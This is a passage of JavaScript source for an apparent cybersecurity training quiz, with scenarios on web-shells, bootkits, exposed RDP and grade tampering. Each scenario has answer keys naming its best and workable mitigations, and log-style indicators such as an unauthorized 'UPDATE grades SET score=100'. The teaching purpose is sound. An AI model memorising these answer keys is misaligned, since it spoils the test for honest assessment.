        compromisedPart: 'Unauthorized cloud sync app presence',
        compromiseReason: 'DLP caught unencrypted exam text, yet restricting unauthorized cloud web/sync portals stops personal Drive uploads altogether.',
        l1: 'Someone used a personal Google Drive sync page on a lab server to upload copies of upcoming exam files.',
        l2: 'Proxy telemetry shows unauthorized uploads of exam folders to personal consumer cloud storage.',
        l3: 'Consumer cloud storage portals serve as easy exfiltration channels; restrict web-based content to block unauthorized upload sites.',
        l4: 'Unauthorized cloud-drive uploads bypass traditional mail filters; restricting web-based content blocks unapproved consumer storage.',
        l5: 'DLP content inspection may miss password-wrapped exam archives uploaded to consumer drives; restricting web-based content to enterprise-approved storage closes the channel.'
      },
      {
        id: 'P5-Q16', attackType: 'UEFI / MBR Persistence', title: 'Boot Sector Modification Alert on Shutdown',
        indicator: 'TPM PCR mismatch detected · unauthorized write to /boot/efi',
        best: 'M1046', workable: 'M1029',
        compromisedPart: 'Host boot-chain integrity compromised',
        compromiseReason: 'Shipping logs recorded the alert, yet enabling Boot Integrity (Secure Boot) prevents tampered bootloaders from running.',
        l1: 'Before leaving, the malware tried to alter the server startup boot files so it survives even a full OS reinstall.',
        l2: 'Hardware integrity checks detected unauthorized tampering in /boot/efi and TPM PCR drift.',
        l3: 'EFI/bootkit tampering survives OS-level cleanup; enforce Boot Integrity (UEFI Secure Boot + signed bootloaders).',
        l4: 'Pre-OS bootloader tampering undermines kernel trust; Boot Integrity rejects unsigned EFI binaries at power-on.',
        l5: 'Off-host log storage preserves forensic evidence of /boot/efi modification without preventing bootkit execution; Boot Integrity enforces cryptographic Secure Boot verification.'
      },
      {
        id: 'P5-Q17', attackType: 'Persistent Web-Shell Siphon', title: 'Hidden Web-Shell Exporting DB Rows Slowly',
        indicator: 'POST /assets/img_cache.php exfiltrating JSON rows slowly',
        best: 'M1049', workable: 'M1020',
        compromisedPart: 'Web-shell remains active on server',
        compromiseReason: 'TLS inspection spotted outbound traffic, yet removing the malicious PHP web-shell with antimalware is needed to stop siphoning.',
        l1: 'Even after blocking big transfers, a secret PHP backdoor file is slowly trickling out student data in tiny JSON replies.',
        l2: 'Web logs show tiny periodic POST calls to /assets/img_cache.php returning serialized database rows.',
        l3: 'Slow low-and-slow web-shell data siphoning evades volume thresholds; quarantine the malicious backdoor file with Antimalware.',
        l4: 'Persistent web-shell executes arbitrary SQL queries on demand; Antimalware detection quarantines the rogue PHP script.',
        l5: 'TLS inspection flags anomalous response cadence without deleting /assets/img_cache.php from disk; endpoint Antimalware must quarantine the active web-shell.'
      },
      {
        id: 'P5-Q18', attackType: 'Unauthorized RDP Control', title: 'External Attacker Watching Admin Desktop',
        indicator: 'xrdp ({host}): interactive GUI session from {extIp} after hours',
        best: 'M1035', workable: 'M1032',
        compromisedPart: 'Exposed remote-desktop port open to WAN',
        compromiseReason: 'MFA stopped password-only retries, yet leaving RDP exposed to the public internet still risks RDP parser CVEs.',
        l1: 'An outsider connected straight to a server graphical desktop (RDP) from the internet after midnight.',
        l2: 'Session logs show an interactive RDP login from external IP {extIp} directly to {host}:3389.',
        l3: 'Publicly reachable RDP invites interactive takeover and pre-auth CVEs; limit access over the network via VPN/bastion allowlists.',
        l4: 'Direct WAN exposure of RDP exposes interactive desktop sessions; restricting network resource access places RDP strictly behind authenticated VPN.',
        l5: 'Enforcing MFA on RDP logins does not shield port 3389 against pre-authentication RDP parser CVEs from {extIp}; limiting network resource access removes RDP from public WAN.'
      },
      {
        id: 'P5-Q19', attackType: 'Exam Score Database Tamper', title: 'Direct SQL UPDATE Altered Course Marks',
        indicator: 'db audit: unapproved UPDATE grades SET score=100 from app user',
        best: 'M1026', workable: 'M1053',
        compromisedPart: 'Excessive DB write privilege left on read-only app',
        compromiseReason: 'Backups restored original marks, yet stripping excessive DB write rights via privileged account management prevents re-tampering.',
        l1: 'An intruder used the web app’s database user to secretly change student grades because that user had full write rights everywhere.',
        l2: 'Database audit logs show unauthorized UPDATE grades queries executed by a reporting account that only needed SELECT.',
        l3: 'Over-privileged DB service account enabled grade tampering; enforce least privilege via Privileged Account Management.',
        l4: 'Reporting credentials holding unnecessary UPDATE/ADMIN grants enabled integrity tampering; Privileged Account Management restricts DB roles.',
        l5: 'Restoring tampered rows from Data Backup fixes historical marks without removing excessive UPDATE grants on the reporting DB user until Privileged Account Management enforces least privilege.'
      },
      {
        id: 'P5-Q20', attackType: 'Threat Intel IOC Sweep', title: 'Uncertain IOC Hash Seen Across Multiple Nodes',
        indicator: 'Beacon IP {extIp} & hash 8f9a... observed in external campaign',
        best: 'M1019', workable: 'M1047',
        compromisedPart: 'Cross-campaign attribution blind spot',
        compromiseReason: 'Local log audits confirmed one host hit {extIp}, yet Threat Intelligence Program reveals the full multi-host adversary campaign.',
        l1: 'Several servers contacted a weird IP ({extIp}) with a strange file hash, and we need threat intel feeds to see if it matches a known attack group.',
        l2: 'SIEM shows {host} and two lab PCs contacting {extIp} with unknown binary hash 8f9a...; correlate against external IOC feeds.',
        l3: 'Isolated local logs cannot confirm wider adversary infrastructure; use a Threat Intelligence Program to map campaign IOCs and scope.',
        l4: 'Cross-host beaconing to {extIp} requires external IOC enrichment; Threat Intelligence Program identifies adversary TTPs and sibling indicators.',
        l5: 'Local log auditing verifies isolated host connections to {extIp} without surfacing companion C2 domains and hashes used across the campus; Threat Intelligence Program provides campaign-wide scoping.'
      }
    ]
  };

  const TRACK_LABELS = {
    web: 'Web App Track',
    identity: 'Identity & Auth Track',
    endpoint: 'Endpoint & Host Track',
    network: 'Network & Perimeter Track',
    cloud: 'Cloud & Container Track'
  };

  const TRACK_BY_ID = {
    // Phase 1
    'P1-Q01': 'network', 'P1-Q02': 'web', 'P1-Q03': 'network', 'P1-Q04': 'web',
    'P1-Q05': 'endpoint', 'P1-Q06': 'endpoint', 'P1-Q07': 'web', 'P1-Q08': 'network',
    'P1-Q09': 'cloud', 'P1-Q10': 'web', 'P1-Q11': 'network', 'P1-Q12': 'identity',
    'P1-Q13': 'identity', 'P1-Q14': 'cloud', 'P1-Q15': 'endpoint', 'P1-Q16': 'identity',
    'P1-Q17': 'cloud', 'P1-Q18': 'cloud', 'P1-Q19': 'endpoint', 'P1-Q20': 'identity',
    // Phase 2
    'P2-Q01': 'identity', 'P2-Q02': 'network', 'P2-Q03': 'endpoint', 'P2-Q04': 'identity',
    'P2-Q05': 'web', 'P2-Q06': 'cloud', 'P2-Q07': 'web', 'P2-Q08': 'identity',
    'P2-Q09': 'network', 'P2-Q10': 'endpoint', 'P2-Q11': 'network', 'P2-Q12': 'identity',
    'P2-Q13': 'endpoint', 'P2-Q14': 'cloud', 'P2-Q15': 'endpoint', 'P2-Q16': 'network',
    'P2-Q17': 'endpoint', 'P2-Q18': 'cloud', 'P2-Q19': 'endpoint', 'P2-Q20': 'web',
    // Phase 3
    'P3-Q01': 'web', 'P3-Q02': 'web', 'P3-Q03': 'endpoint', 'P3-Q04': 'web',
    'P3-Q05': 'web', 'P3-Q06': 'web', 'P3-Q07': 'endpoint', 'P3-Q08': 'endpoint',
    'P3-Q09': 'cloud', 'P3-Q10': 'web', 'P3-Q11': 'identity', 'P3-Q12': 'web',
    'P3-Q13': 'endpoint', 'P3-Q14': 'identity', 'P3-Q15': 'endpoint', 'P3-Q16': 'endpoint',
    'P3-Q17': 'network', 'P3-Q18': 'cloud', 'P3-Q19': 'web', 'P3-Q20': 'network',
    // Phase 4
    'P4-Q01': 'identity', 'P4-Q02': 'web', 'P4-Q03': 'endpoint', 'P4-Q04': 'identity',
    'P4-Q05': 'endpoint', 'P4-Q06': 'endpoint', 'P4-Q07': 'endpoint', 'P4-Q08': 'identity',
    'P4-Q09': 'cloud', 'P4-Q10': 'endpoint', 'P4-Q11': 'cloud', 'P4-Q12': 'network',
    'P4-Q13': 'endpoint', 'P4-Q14': 'identity', 'P4-Q15': 'endpoint', 'P4-Q16': 'endpoint',
    'P4-Q17': 'identity', 'P4-Q18': 'web', 'P4-Q19': 'web', 'P4-Q20': 'identity',
    // Phase 5
    'P5-Q01': 'network', 'P5-Q02': 'cloud', 'P5-Q03': 'endpoint', 'P5-Q04': 'identity',
    'P5-Q05': 'endpoint', 'P5-Q06': 'network', 'P5-Q07': 'network', 'P5-Q08': 'identity',
    'P5-Q09': 'identity', 'P5-Q10': 'endpoint', 'P5-Q11': 'web', 'P5-Q12': 'web',
    'P5-Q13': 'network', 'P5-Q14': 'identity', 'P5-Q15': 'cloud', 'P5-Q16': 'endpoint',
    'P5-Q17': 'web', 'P5-Q18': 'network', 'P5-Q19': 'web', 'P5-Q20': 'endpoint'
  };

  function createMatchContext() {
    return {
      track: null, // Locked when Phase 1 Recon is drawn
      vars: {
        ipA: pick(POOLS.ipA),
        ipB: pick(POOLS.ipB),
        dbIp: pick(POOLS.dbIp),
        extIp: pick(POOLS.extIp),
        host: pick(POOLS.host),
        user: pick(POOLS.user),
        vendor: pick(POOLS.vendor),
        cfg: pick(POOLS.cfg),
        dbg: pick(POOLS.dbg),
        cron: pick(POOLS.cron),
        tmp: pick(POOLS.tmp),
        ticket: pick(POOLS.ticket),
        rate: pick(POOLS.rate),
        sudoEditor: pick(['/usr/bin/vim', '/usr/bin/nano', '/usr/bin/less'])
      }
    };
  }

  function instantiateQuestion(slot, levelNum, vars) {
    const scenarioText = slot[`l${levelNum}`] || slot.l1;
    const track = slot.track || TRACK_BY_ID[slot.id] || 'network';
    const weekLabel = `Phase ${slot._stage} · L${levelNum} · ${TRACK_LABELS[track] || track}`;
    return {
      id: `${slot.id}-L${levelNum}`,
      baseId: slot.id,
      track,
      trackLabel: TRACK_LABELS[track] || track,
      startingStage: slot._stage,
      attackType: slot.attackType,
      title: fill(slot.title, vars),
      moocWeek: weekLabel,
      indicator: fill(slot.indicator, vars),
      description: fill(scenarioText, vars),
      bestMitigation: slot.best,
      workableMitigation: slot.workable,
      validCounters: [slot.best],
      workableCounters: [slot.workable],
      compromisedPart: slot.compromisedPart,
      compromiseReason: slot.compromiseReason,
      isFalsePositive: Boolean(slot.isFalsePositive)
    };
  }

  // Build complete 5 × 5 × 20 = 500 static-inspectable bank + dynamic builder
  function buildBank() {
    const bank = {};
    const defaultVars = {
      ipA: '10.10.1.5', ipB: '10.20.4.18', dbIp: '10.20.4.2', extIp: '185.220.101.44',
      host: 'portal-web-01', user: 'intern_raj', vendor: 'contractor_2024',
      cfg: '/opt/campus/run.cfg', dbg: '/debug/phpinfo.php', cron: '/etc/cron.d/sync',
      tmp: '/tmp/.cache/sync.py', ticket: '#CHG-402', rate: '420', sudoEditor: '/usr/bin/vim'
    };

    for (let lvl = 1; lvl <= 5; lvl += 1) {
      bank[lvl] = {};
      for (let stage = 1; stage <= 5; stage += 1) {
        bank[lvl][stage] = ARCHETYPES[stage].map((slot) => {
          const withStage = { ...slot, _stage: stage };
          return instantiateQuestion(withStage, lvl, defaultVars);
        });
      }
    }
    return bank;
  }

  let customQuestionsByKey = {};
  let activePackMeta = null;

  function setCustomQuestions(rows, meta = null) {
    customQuestionsByKey = {};
    if (!Array.isArray(rows)) return;
    rows.forEach((row, idx) => {
      const lvl = Number(row.level) || 1;
      const stg = Number(row.stage) || 1;
      const key = `${lvl}-${stg}`;
      if (!customQuestionsByKey[key]) customQuestionsByKey[key] = [];
      customQuestionsByKey[key].push({
        id: row.id || `CUSTOM-${lvl}-${stg}-${idx + 1}`,
        baseId: row.id || `CUSTOM-${lvl}-${stg}-${idx + 1}`,
        startingStage: stg,
        attackType: row.attackType || 'Custom Scenario',
        title: row.title,
        moocWeek: `Phase ${stg} · L${lvl} · Custom`,
        indicator: row.indicator || 'Custom Telemetry Alert',
        description: row.description,
        bestMitigation: row.best,
        workableMitigation: row.workable,
        validCounters: [row.best],
        workableCounters: [row.workable],
        compromisedPart: row.compromisedPart || 'Partial residual exposure',
        compromiseReason:
          row.compromiseReason || 'Sub-optimal control mitigated symptoms without fixing root cause.',
        isFalsePositive: Boolean(row.isFalsePositive)
      });
    });
    activePackMeta = meta;
  }

  function clearCustomQuestions() {
    customQuestionsByKey = {};
    activePackMeta = null;
  }

  function getCustomPackMeta() {
    return activePackMeta;
  }

  function pickDynamicQuestion(levelId, stage, excludeIds = new Set(), matchContext = null) {
    const customPool = (customQuestionsByKey[`${levelId}-${stage}`] || []).filter(
      (q) => !excludeIds.has(q.baseId)
    );
    if (customPool.length > 0) {
      return { ...pick(customPool) };
    }

    const pool = ARCHETYPES[stage] || ARCHETYPES[1];
    const unplayed = pool.filter((q) => !excludeIds.has(q.id));
    const candidatePool = unplayed.length > 0 ? unplayed : pool;

    let chosenPool = candidatePool;
    if (matchContext && matchContext.track) {
      const sameTrack = candidatePool.filter((q) => (TRACK_BY_ID[q.id] || 'network') === matchContext.track);
      if (sameTrack.length > 0) {
        chosenPool = sameTrack;
      }
    }

    const chosen = pick(chosenPool);
    const track = TRACK_BY_ID[chosen.id] || 'network';
    if (matchContext && !matchContext.track) {
      matchContext.track = track;
    }

    const vars =
      matchContext && matchContext.vars
        ? matchContext.vars
        : createMatchContext().vars;

    return instantiateQuestion({ ...chosen, _stage: stage, track }, levelId, vars);
  }

  function hydrateQuestionsFromRows(rows) {
    if (!Array.isArray(rows) || rows.length === 0) return false;
    const grouped = { 1: new Map(), 2: new Map(), 3: new Map(), 4: new Map(), 5: new Map() };

    rows.forEach((r) => {
      const lvl = Number(r.level) || 1;
      const stg = Number(r.stage) || 1;
      if (!grouped[stg]) return;
      const baseId = String(r.id || '').replace(/-L[1-5]$/, '') || `EXT-${stg}-${grouped[stg].size + 1}`;
      if (!grouped[stg].has(baseId)) {
        grouped[stg].set(baseId, {
          id: baseId,
          attackType: r.attackType || 'Scenario',
          title: r.title,
          indicator: r.indicator || '',
          best: r.best,
          workable: r.workable,
          compromisedPart: r.compromisedPart || '',
          compromiseReason: r.compromiseReason || '',
          isFalsePositive: r.isFalsePositive === true || String(r.isFalsePositive).toLowerCase() === 'true'
        });
      }
      const slot = grouped[stg].get(baseId);
      slot[`l${lvl}`] = r.description;
      if (r.track) {
        TRACK_BY_ID[baseId] = String(r.track).trim();
      }
    });

    for (let stg = 1; stg <= 5; stg += 1) {
      if (grouped[stg].size > 0) {
        ARCHETYPES[stg] = Array.from(grouped[stg].values());
      }
    }
    return true;
  }

  function exportFlatQuestions() {
    const rows = [];
    for (let lvl = 1; lvl <= 5; lvl += 1) {
      for (let stage = 1; stage <= 5; stage += 1) {
        ARCHETYPES[stage].forEach((slot) => {
          rows.push({
            id: `${slot.id}-L${lvl}`,
            level: lvl,
            stage,
            track: TRACK_BY_ID[slot.id] || 'network',
            attackType: slot.attackType,
            title: slot.title,
            indicator: slot.indicator,
            description: slot[`l${lvl}`] || slot.l1,
            best: slot.best,
            workable: slot.workable,
            compromisedPart: slot.compromisedPart,
            compromiseReason: slot.compromiseReason,
            isFalsePositive: Boolean(slot.isFalsePositive)
          });
        });
      }
    }
    return rows;
  }

  return {
    QUESTION_BANK: buildBank(),
    createMatchContext,
    pickDynamicQuestion,
    setCustomQuestions,
    clearCustomQuestions,
    getCustomPackMeta,
    hydrateQuestionsFromRows,
    exportFlatQuestions
  };
})();
